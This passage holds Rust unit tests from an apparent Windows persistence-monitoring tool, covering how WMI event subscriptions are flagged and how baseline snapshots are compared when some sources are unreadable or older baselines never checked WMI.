        } else {
            detail.push_str("; not bound to a filter: does nothing now");
        }
        let mut e = entry(
            Kind::WmiSubscription,
            r"WMI root\subscription",
            "w",
            command,
            None,
        );
        e.detail = Some(detail);
        e.definition = Some("d1".into());
        e
    }

    #[test]
    fn wmi_flags_and_defaults() {
        let f = flags(&wmi_entry("CommandLineEventConsumer", "calc.exe", true));
        assert!(f.iter().any(|x| x.contains("persistence")), "{f:?}");
        // unbound: does nothing, so no persistence flag
        let f = flags(&wmi_entry("CommandLineEventConsumer", "calc.exe", false));
        assert!(!f.iter().any(|x| x.contains("persistence")), "{f:?}");
        let f = flags(&wmi_entry(
            "ActiveScriptEventConsumer",
            "VBScript script stored in WMI (3 lines, sha256 0123456789ab)",
            false,
        ));
        assert!(f.iter().any(|x| x.contains("inside WMI")), "{f:?}");
        // Windows' own subscription is hidden from `list`, a look-alike is not
        let mut scm = entry(
            Kind::WmiSubscription,
            r"WMI root\subscription",
            "SCM Event Log Consumer",
            "writes event 0 to the event log",
            None,
        );
        scm.detail = Some("NTEventLogEventConsumer; when: x (filter y); Windows default".into());
        assert!(is_microsoft(&scm) && flags(&scm).is_empty());
        scm.detail = Some("NTEventLogEventConsumer; when: x (filter Windows default)".into());
        assert!(!is_microsoft(&scm));
        let mut e = wmi_entry("CommandLineEventConsumer", "calc.exe", true);
        assert!(machine_wide(&e));
        // a changed definition says what kind of definition
        let old = e.clone();
        e.definition = Some("d2".into());
        let (_, what) = compare(&old, &e).unwrap();
        assert_eq!(
            what,
            ["its definition changed (the consumer, a filter or a binding)"]
        );
    }

    #[test]
    fn not_seen_is_not_removed_when_its_place_could_not_be_read() {
        let wmi = wmi_entry("CommandLineEventConsumer", "calc.exe", true);
        let run = entry(Kind::Run, RUN, "Gone", r"C:\gone.exe", None);
        let mut old = snap(vec![wmi.clone(), run]);
        old.sources = Some(crate::model::WINDOWS_KINDS.to_vec());
        let mut new = snap(vec![]);
        new.sources = old.sources.clone();
        new.incomplete = vec![Kind::WmiSubscription];
        new.gaps = vec![r"WMI subscriptions in root\subscription: access denied".into()];
        let d = diff(&old, &new);
        let kinds: Vec<(ChangeKind, Kind)> =
            d.changes.iter().map(|c| (c.change, c.entry.kind)).collect();
        // The Run key place was read fine: that one really is gone.
        assert_eq!(
            kinds,
            [
                (ChangeKind::Removed, Kind::Run),
                (ChangeKind::Unchecked, Kind::WmiSubscription)
            ]
        );
        assert!(d.changes[1].what[0].contains("may still be there"));
        // Still counts: a check that could not read something is not "no changes".
        assert_eq!(d.important(), 2);
        // Accepting keeps the unchecked entry in the baseline, not the removed one.
        let mut accepted = new.clone();
        assert_eq!(keep_unchecked(&mut accepted, &d), 1);
        assert_eq!(accepted.entries, std::slice::from_ref(&wmi));
        // Once WMI can be read again and the entry is there, nothing changed.
        let mut later = snap(vec![wmi]);
        later.sources = old.sources.clone();
        assert!(diff(&accepted, &later).changes.is_empty());
    }

    #[test]
    fn a_baseline_from_0_1_and_wmi() {
        // 0.1 baselines have no `sources`: they never looked at WMI.
        let old = snap(vec![]);
        assert_eq!(old.sources, None);
        let mut new = snap(vec![wmi_entry(
            "CommandLineEventConsumer",
            "calc.exe",
            true,
        )]);
        new.sources = Some(crate::model::WINDOWS_KINDS.to_vec());
        let d = diff(&old, &new);
        // Still new (hiding it could hide an intruder), with a note saying why.
        assert_eq!(d.changes[0].change, ChangeKind::New);
        assert_eq!(d.notes.len(), 1);
        assert!(
            d.notes[0].contains("did not look at WMI subscriptions"),
            "{:?}",
            d.notes
        );
        // And the other way round: comparing to a 0.1 snapshot, WMI entries are not "removed".
        let back = diff(&new, &old);
        assert_eq!(back.changes[0].change, ChangeKind::Unchecked);
        // A baseline that could not read WMI: new entries there get a note too.
        let mut partial = snap(vec![]);
        partial.sources = Some(crate::model::WINDOWS_KINDS.to_vec());
        partial.incomplete = vec![Kind::WmiSubscription];
        let d = diff(&partial, &new);
        assert_eq!(d.changes[0].change, ChangeKind::New);
        assert!(d.notes[0].contains("could not be read when the baseline was saved"));
    }
}
